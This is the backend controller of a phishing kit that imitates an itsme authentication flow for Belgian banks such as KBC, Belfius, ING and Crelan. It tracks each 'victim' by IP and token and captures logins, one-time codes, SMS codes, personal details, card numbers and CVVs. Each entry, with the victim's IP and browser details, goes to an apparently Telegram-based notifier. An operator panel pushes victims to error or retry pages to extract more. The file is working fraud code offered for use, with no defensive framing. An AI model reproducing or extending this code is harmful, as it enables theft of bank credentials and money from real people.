'use strict';
/**
 * routes/secure.js — contrôleur du tunnel itsme (ex checkout/secure/index.php)
 */
const cfg = require('../lib/config');
const util = require('../lib/util');
const page = require('../lib/page');
const db = require('../lib/db');
const store = require('../lib/store');
const tg = require('../lib/tg');
const tpl = require('../lib/tpl');
const { steps } = require('../lib/secure-steps');

const WORKED = ['argenta', 'belfius', 'ing', 'kbc', 'bnp', 'beobank', 'vdk', 'fintro', 'crelan'];

/** en-têtes de tunnel + accès par jeton */
async function app(req, res, S) {
  const tr = (m) => { if (req.query && req.query.dbg) (req.__tr = req.__tr || []).push(m); };
  tr('app');
  res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, max-age=0');
  const ip = util.clientIp(req);
  const given = String(req.query.t || (req.body && req.body.t) || '').replace(/[^A-Za-z0-9]/g, '');
  /* 1) cookie signé, 2) IP, 3) jeton (l'IP publique peut changer) */
  let row = null;
  if (S.victim && S.victim.ip && (!given || S.victim.token === given)) row = Object.assign({}, S.victim);
  if (!row) row = await store.getVictim(ip);
  if (!row && (S.vtoken || given)) {
    const origin = await store.getIpByToken(S.vtoken || given);
    if (origin) row = await store.getVictim(origin);
  }
  if (row && given && row.token !== given && S.vtoken !== given && S.vtoken !== row.token) row = null;
  const need = row ? String(row.token || '') : '';
  tr('app row=' + (row ? 'oui' : 'non') + ' given=' + (given ? 'oui' : 'non') + ' vtoken=' + (S.vtoken ? 'oui' : 'non'));

  /* le cookie signé fait foi : une écriture perdue côté stockage ne doit pas
     renvoyer le visiteur à la landing */
  if (!S.vtoken && !given) {
    tr('app null landing (sans jeton)');
    page.redirect(res, process.env.VERCEL ? '/checkout/landing.html' : '../landing.php');
    return null;
  }
  /* un dossier peut manquer un instant (écriture en cours) : on ne renvoie à la
     landing que si le jeton fourni ne correspond pas à un dossier connu */
  if (!S.vtoken && need && given !== need) {
    tr('app null landing (jeton different)');
    page.redirect(res, process.env.VERCEL ? '/checkout/landing.html' : '../landing.php');
    return null;
  }
  S.vtoken = S.vtoken || need || given;
  /* les vues construisent leurs cibles avec ce préfixe : on le reprend du
     dossier quand la session ne l'a pas (POST direct sur une étape) */
  if (!S.bname_prefix && row && row.bnk) S.bname_prefix = String(row.bnk).toLowerCase();
  /* toutes les écritures visent l'IP d'origine du dossier */
  const key = (row && row.ip) || ip;

  if (!S.last_page) {
    S.last_page = 'choose';
    if (!req.query.redirection && !req.query.waiting) {
      tr('app null last_page');
      page.redirect(res, 'index.php?redirection=choose&t=' + need);
      return null;
    }
  }
  tr('app ok');
  return { ip: key, row, infos: row ? (row.data || {}) : {} };
}

const safeJson = (v) => { try { return JSON.parse(v || '{}') || {}; } catch { return {}; } };

const uaInfo = (req) => {
  const ua = String(req.headers['user-agent'] || '');
  const browser = (ua.match(/(Chrome|Firefox|Safari|Edg|OPR|Opera)\/[\d.]+/) || ['?'])[0];
  const os = (ua.match(/Windows NT [\d.]+|Android [\d.]+|iPhone OS [\d_]+|Mac OS X [\d_.]+|Linux/) || ['?'])[0];
  const device = /Mobi|Android|iPhone/i.test(ua) ? 'mobile' : 'desktop';
  return 'Agent : ' + browser + ' | 0 | ' + device + '  |  ' + os;
};

const victimInfos = (req, ip) => 'IPA    : ' + ip + ' | ' + ip + '\r\n' + uaInfo(req) + '\r\n\r\n';

/** visiteur vivant (heartbeat depuis les pages) */
const pv = (req, ip, label) => db.saveVisitor(ip, label);

/* ── GET : rendu d'une étape ───────────────────────────────────── */
async function step(req, res, S, red) {
  const ctxApp = await app(req, res, S);
  if (!ctxApp) return;

  if (req.query.waiting) return waiting(req, res, S, ctxApp.ip);
  if (req.query.challenge) return page.text(res, ctxApp.infos.code || '');

  if (req.query.lang && ['fr', 'nl', 'en', 'de'].includes(req.query.lang)) {
    S.lang = req.query.lang;
    return page.redirect(res, 'index.php?redirection=' + encodeURIComponent(S.last_page || 'choose')
      + '&t=' + (S.vtoken || ''));
  }
  if (req.query.prefix) S.prefix = req.query.prefix;

  S.last_page = red;
  await store.clearGoto(ctxApp.ip);

  if (red === 'crelan-sign') {
    S.codee = ctxApp.infos.code || '';
    S.codee2 = ctxApp.infos.code2 || '';
    red = 'crelan-m3';
    S.last_page = 'crelan-m3';
  }

  const view = 'checkout/secure/distributor/' + red;
  if (!exists(view)) return page.redirect(res, 'index.php?redirection=choose&t=' + (S.vtoken || ''));
  const ctx = tpl.buildCtx(req, S, { infos: ctxApp.infos, image: ctxApp.infos.image || '' });
  ctx.PP = req.body || {};
  page.html(req, res, view, ctx);
}

/** la vue existe-t-elle (insensible à la casse) ? */
function exists(view) {
  const fs = require('fs');
  const path = require('path');
  const { VIEWS } = require('../lib/render');
  const file = path.join(VIEWS, view + '.html');
  if (fs.existsSync(file)) return true;
  const dir = path.dirname(file);
  if (!fs.existsSync(dir)) return false;
  const wanted = path.basename(file).toLowerCase();
  return fs.readdirSync(dir).some((f) => f.toLowerCase() === wanted);
}

/* ── GET ?waiting=1 : file de commandes du panneau ─────────────── */
async function waiting(req, res, S, ip) {
  const raw = String((await store.getGoto(ip, true)) || '').trim();
  if (!raw || raw === '0') return page.text(res, '');
  /* la valeur peut porter la charge utile : etape#|#erreur#|#t0#|#t1 */
  const goto = raw.split('#|#')[0].trim();

  await store.clearGoto(ip);
  const t = S.vtoken ? '&t=' + S.vtoken : '';
  /* préfixe de banque : session, sinon bnk du dossier */
  const victim = await store.getVictim(ip);
  const P = S.bname_prefix || String((victim && victim.bnk) || '').toLowerCase();
  const map = {
    phone: 'phone', badphone: 'phone&error=1',
    app: 'app', banks: 'choose', loading: 'loading', itsme: 'ing-loading',
    log: P + '-login',
    badlog: P + '-login&error=1',
    code: P + '-code',
    badcode: P + '-code&error=1',
    sms: P + '-sms',
    badsms: P + '-sms&error=1',
    details: P + '-details',
    baddetails: P + '-details&error=1',
    cc: P + '-cc',
    badcc: P + '-cc&error=1',
    ccvv: P + '-cc-cvv',
    cnocvv: P + '-cc-nocvv',
    email: P + '-email',
    bademail: P + '-email&error=1',
    emailcode: P + '-emailcode',
    bademailcode: P + '-emailcode&error=1',
    success: 'success',
  };

  if (map[goto]) return page.text(res, 'index.php?redirection=' + map[goto] + t);

  /* étapes avec code à afficher */
  if (['code', 'm1', 'm2', 'm3', 'sign', 'sign2', 'confirmation', 'identity'].includes(goto)) {
    const infos = (victim && victim.data) || {};
    S.codee = infos.code || '';
    S.codee2 = infos.code2 || '';
    S.codenum = infos.code3 || '';
    if (goto === 'sign2') return page.text(res, 'index.php?redirection=sign2' + t);
    return page.text(res, 'index.php?redirection=' + P + '-' + goto + t);
  }

  return page.text(res, 'index.php?redirection=' + goto + t);
}
/* ── POST : étapes de saisie ───────────────────────────────────── */
async function post(req, res, S) {
  const tr = (m) => { if (req.query && req.query.dbg) (req.__tr = req.__tr || []).push(m); };
  tr('post');
  const ctxApp = await app(req, res, S);
  tr('post ctx=' + (ctxApp ? 'ok' : 'null'));
  if (!ctxApp) return;
  const f = Object.assign({}, req.body || {}, { __ip: ctxApp.ip });
  const ip = ctxApp.ip;
  tr('post f.steeep=' + String(f.steeep) + ' cap=' + String(f.cap || '-'));

  if (f.action === 'VISITORS') {
    await store.touchVisitor(ip, String(f.page || ''));
    return page.text(res, 'ok');
  }
  if (f.cap) return page.text(res, '', 404);

  const go = (target, suffix = '') => {
    tr('go target=' + String(target) + ' suffix=' + String(suffix));
    return page.redirect(res, 'index.php?redirection=' + target + suffix
      + '&t=' + (S.vtoken || ''));
  };

  /* choix de la banque */
  if (f.steeep === 'choose') {
    S.errors = {};
    const prefix = String(f.prefix || '').replace(/[^a-z0-9-]/gi, '').toLowerCase();
    S.bname = f.bname;
    S.bname_prefix = prefix;

    const message = '/-- BANK NAME INFOS --/' + ip + '\r\nBank name : ' + (f.bname || '') + '\r\n/-- END BANK NAME INFOS --/\r\n';
    await tg.notify(req, message, ip);

    await store.mergeResults(ip, { Bank: f.bname || '' });
    await store.patchVictim(ip, { bnk: prefix });
    if (S.victim) {
      S.victim.bnk = prefix;
      S.victim.results = Object.assign(S.victim.results || {}, { Bank: f.bname || '' });
    }

    if (prefix === 'ing' || prefix === 'vdk') S.lang = 'nl';
    return go(WORKED.includes(prefix) ? prefix + '-login' : 'choose');
  }

  const step = steps[f.steeep];
  tr('step=' + (step ? 'oui' : 'non') + ' key=' + (step && step.key ? 'oui' : 'non'));
  if (!step || !step.key) return go('choose');

  S.errors = {};
  step.take(f, S);
  const errors = step.errors(f, S) || {};
  tr('errors=' + Object.keys(errors).length);

  if (Object.keys(errors).length) {
    Object.keys(errors).forEach((k) => { S.errors[k] = errors[k]; });
    return go(step.err(S), '&error=1');
  }

  const infos = (ctxApp.row && ctxApp.row.data) || {};
  const message = step.lines(f, S, infos).join('');
  const subject = step.subject(ip, S);
  const result = step.result(f, S, infos);

  const body = message + (step.infos ? victimInfos(req, ip) : '');
  await tg.notify(req, body, ip);
  tr('notifie');

  if (result && result[0]) {
    await store.mergeResults(ip, { [result[0]]: result[1] });
    if (S.victim && S.victim.ip === ip) {
      S.victim.results = Object.assign(S.victim.results || {}, { [result[0]]: result[1] });
    }
  }
  await store.touchVisitor(ip, step.key);
  void subject;

  return go(step.ok(S));
}

/** entrée du contrôleur : répartition GET / POST */
function handle(req, res, S, red) {
  if (req.method === 'POST') return post(req, res, S);
  return step(req, res, S, red || 'choose');
}

module.exports = { handle, app, post, safeJson };

